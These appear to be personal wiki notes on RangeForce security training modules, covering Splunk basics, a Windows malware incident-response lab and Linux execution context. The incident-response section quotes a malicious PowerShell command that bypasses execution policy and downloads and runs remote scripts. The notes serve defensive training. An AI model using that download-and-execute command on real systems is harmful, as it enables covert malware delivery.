Welcome to the rangeforce wiki!

### PREREQUISITES

Foundational development concepts
Foundational IT concepts
Fundamental knowledge of Windows Operating Systems
Foundational knowledge of information security concepts
Understanding of how to install and configure software and solutions in Linux and Windows
Foundational web application development knowledge

### LEARNING OUTCOMES

Understand how to leverage log files to help find threats
Understanding of Docker networking and security
Understanding of Kubernetes is used to manage clusters and containers
Gain hands-on experience with popular cybersecurity tools like Splunk, WireShark, and Nmap.

### Red Team
Ethical hackers friendly to your organisation, finding holes that malicious individuals
could exploit. Vulnerability exploitation, PenTesting, Black Box Testing, Social Engineering, WebApp Scanning.

### Blue Team
Responsible for protective measures within an organisation. Infrastructure protection, mitigation,
Incident Response(IR), Operational Security, Threat Hunters, and Digital Forensics.


### Splunk: Basics

Overview
Introductory Splunk module for introducing navigation and basic searches.

NICE: SP-ARC
NICE: OV-TEA
NICE: PR-INF
NICE: SP-TRD
NICE: PR-CDA
Logging
NICE: OM-NET
Splunk
SIEM

**Content**

Splunk is a tool that captures, indexes, and correlates real-time data which can then be used to generate graphs, reports, alerts, dashboards, and visualizations.

In this module, you will learn how to use a Splunk instance which is fed by web transaction, database activity, and system security logs. You will also get familiar with this data as well as the search capabilities that Splunk has to offer.

**LEARNING OUTCOMES**

Navigation and perform basic searches in Splunk.

[Splunk Fundamentals 1](https://www.splunk.com/en_us/training/free-courses/splunk-fundamentals-1.html)
You are a new systems and security operations analyst at Buttercup Games. Your company has a Splunk instance which is fed by web transaction, database activity, and system security logs. You need to get familiar with this data as well as the search capabilities that Splunk has to offer.

### Windows-Process Injection IR (Splunk)

Investigate malware running on a Windows workstation.
This course will show you how a combination of sysmon logging and a SIEM like Splunk can be use to gather information about suspicious activity and track down the source of the problem.

**LEARNING OUTCOMES**
Understand how to use Splunk to investigate malware attacks

There is a malware infestation in Contoso.Azure domain. Fortunately, Sysmon is running on the desktop and log files are accessible in your SIEM. You are on a hunt now — it is your job to track down the latest offender.

_**Investigation**_
First, you have to investigate the situation.

_**Stop The Process**_

Stop-Process -Name "spoolsv"

You stopped the hoarding for the moment. Now you need to install a more extensive Sysmon template to track down the source.

_**Gather More Information**_
The senior specialist mentioned that a more sophisticated Sysmon template, based on an open source project by SwiftOnSecurity, has been made available.
`sysmon -c <config file>` to update the running config of sysmon

_**Investigate the Source**_
_**Find the Second Infected Process**_

```
powershell.exe -ep bypass -w 1 -Command "Start-Job { IEX (iwr http://192.168.0.254/get-catz.ps1 -usebasicparsing)} ; while (!(C:\Tools\SysinternalsSuite\Sysmon.exe -accepteula -c | Select-String -Pattern 'google')) { Start-Sleep 2 } ; Start-Sleep 3 ; (IEX (iwr http://192.168.0.254/get-dogs.ps1 -usebasicparsing))"
```
_**Find the Source**_
* https://www.gngrninja.com/script-ninja/2016/5/29/powershell-getting-started-part-10-jobs
* https://devblogs.microsoft.com/scripting/table-of-basic-powershell-commands/

_**Cleanup**_

### Linux Execution Context

Computer systems balance many different tasks simultaneously. Tasks are grouped into processes that run at various permission levels on various systems. Every time you ask a computer to do something, it is important to be aware of what exactly is going on — which user is running the processes, on which system, out of which directory, etc.

This module lays the foundations for understanding these concepts and how they translate to the real world.
Command Prompt
A key method for interacting with an operating system is doing it via the Command Line Interface (CLI). Although it is often associated with older operating systems and now largely replaced by graphical elements, it is still a very important method for performing a variety of system management and application tasks.
Current User
Linux is a multi-user OS that allows several people to be logged in at the same time.

The whoami command will print out the name of the user that is currently logged in. The id command will show additional details, including the user ID, the numeric value Linux uses to internally track user access.


Hostname
The hostname command displays the machine's name, DNS (Domain Name Service) name, and the IP address. It can be used to change the hostname of your machine to a new one. This is important to note because each unique system has access to different resources, runs different services and likely has different user access permissions, so you need to make sure commands are being run on the correct system.

Directory Navigation
You previously learned how to localize yourself into a Linux machine using pwd. It's important to understand that the shell treats the current working directory as a default location where file operations will take place.

This means that if you are trying to create, delete, or modify a file, the shell will assume that these commands should be executed in your current directory, unless you specify otherwise. It is important to keep an eye on your current directory to avoid accidentally changing or deleting the wrong thing!

The cd (change directory) command will change the working directory. To separate directories, use /. So if you want to change to another directory /var/logs, you need to type cd /var/logs.

A forward slash / by itself or at the beginning of a path refers to the root directory, the base of all other directories. So if you type cd / the shell will change the working directory to the root directory aka /.

You can use .. to go up to the parent directory. If you are at /etc/fonts and type cd .. you go up to /etc. You also can have more than one .. like cd ../.. to move back multiple directories.

Bash Prompt
Throughout the steps in this objective, you may have noticed that each line in the terminal starts with a bit of text called a prompt. The prompt automatically displays the parameters of the current execution context. This is a helpful default of many Linux systems, but may not be configured or supported on all.

The general format of this prompt is:

username@hostname:path $
As you continue through this module, take note of how these values change. You will sometimes see the current path indicated as a ~ which is just an alias value for the current user's home directory.

User Permissions
A regular unprivileged user on Linux can read most files and execute existing applications, but is generally prevented from making system-wide changes or altering files owned by other users. This is a security measure to guarantee that a regular user will not harm the system files or files from other users.

Two key files on all Linux and Unix systems are /etc/passwd and /etc/shadow. The passwd file contains information about users and the shadow file contains hashes that are used to authenticate users.

Authenticating With sudo
As you could see, regular users don't have enough rights to do many things. Inevitably you'll face some situations where commands need to be run with more privileges. These are typically handled by elevating your normal user to root or super user privileges. As the name suggests, this user can do everything a regular user can't, including deleting or modifying any file or directory on the system.

To change your execution context to the higher access levels in Linux, use the sudo (switch user and do something) command.

Interactive Privileged Prompt
Notice that running commands prepended with sudo does not alter your shell prompt since commands will continue to run under your regular user without it. However, there are cases where it is helpful to change the privileges of the entire session with sudo -i. All commands entered after this will run by default with root privileges so be careful!

To return to the normal user context, type exit.

Executing Remote Commands
So far, everything you have done was just on your desktop system. This is basically same as viewing this with GUI. Linux also has a robust mechanism for executing commands on other systems using the SSH (Secure SHell).

SSH to Server
Your network contains another system called server. It also contains an account called student with password student.

You can log into server using SSH as follows:

ssh server

Non-Interactive Login Shell
In addition to opening interactive sessions on a remote host, you can also send commands to other machines using a non-interactive login shell.

This is most often used by automated processes but sometimes you need to extract information from the machines and this can be very helpful.

Privileged Execution via Remote Access
You can also execute remote commands with escalated privileges using sudo, similar to what you saw on the desktop.


Installing packages
sudo can also allow you to install new software packages on Linux systems. The systems in this module are both Ubuntu. This is a Linux distribution that uses the apt command to manage installed software, but there are other methods on other system types.

In this certain case, you discover that you need the tree command on the server. There is an APT package called 'tree', which provides this application.

### Introduction to Regular Expression

### Cloud Security - Shared Responsibility 

### Docker Introduction

### Kubernetes Introduction

### Metasploit Basics

### CVE-2020-1472 Zerologon

### Vim Usage: Beginner

### Introduction to OSI Networking Model

### Command Injection: Find & Exploit (PHP)

### Web Hosting Basics (Apache)

### Ansible Introduction

### YARA Introduction

### Nmap: Basics

### Firewall Overview

### PCAP Forensics: Wireshark

### Password Cracking
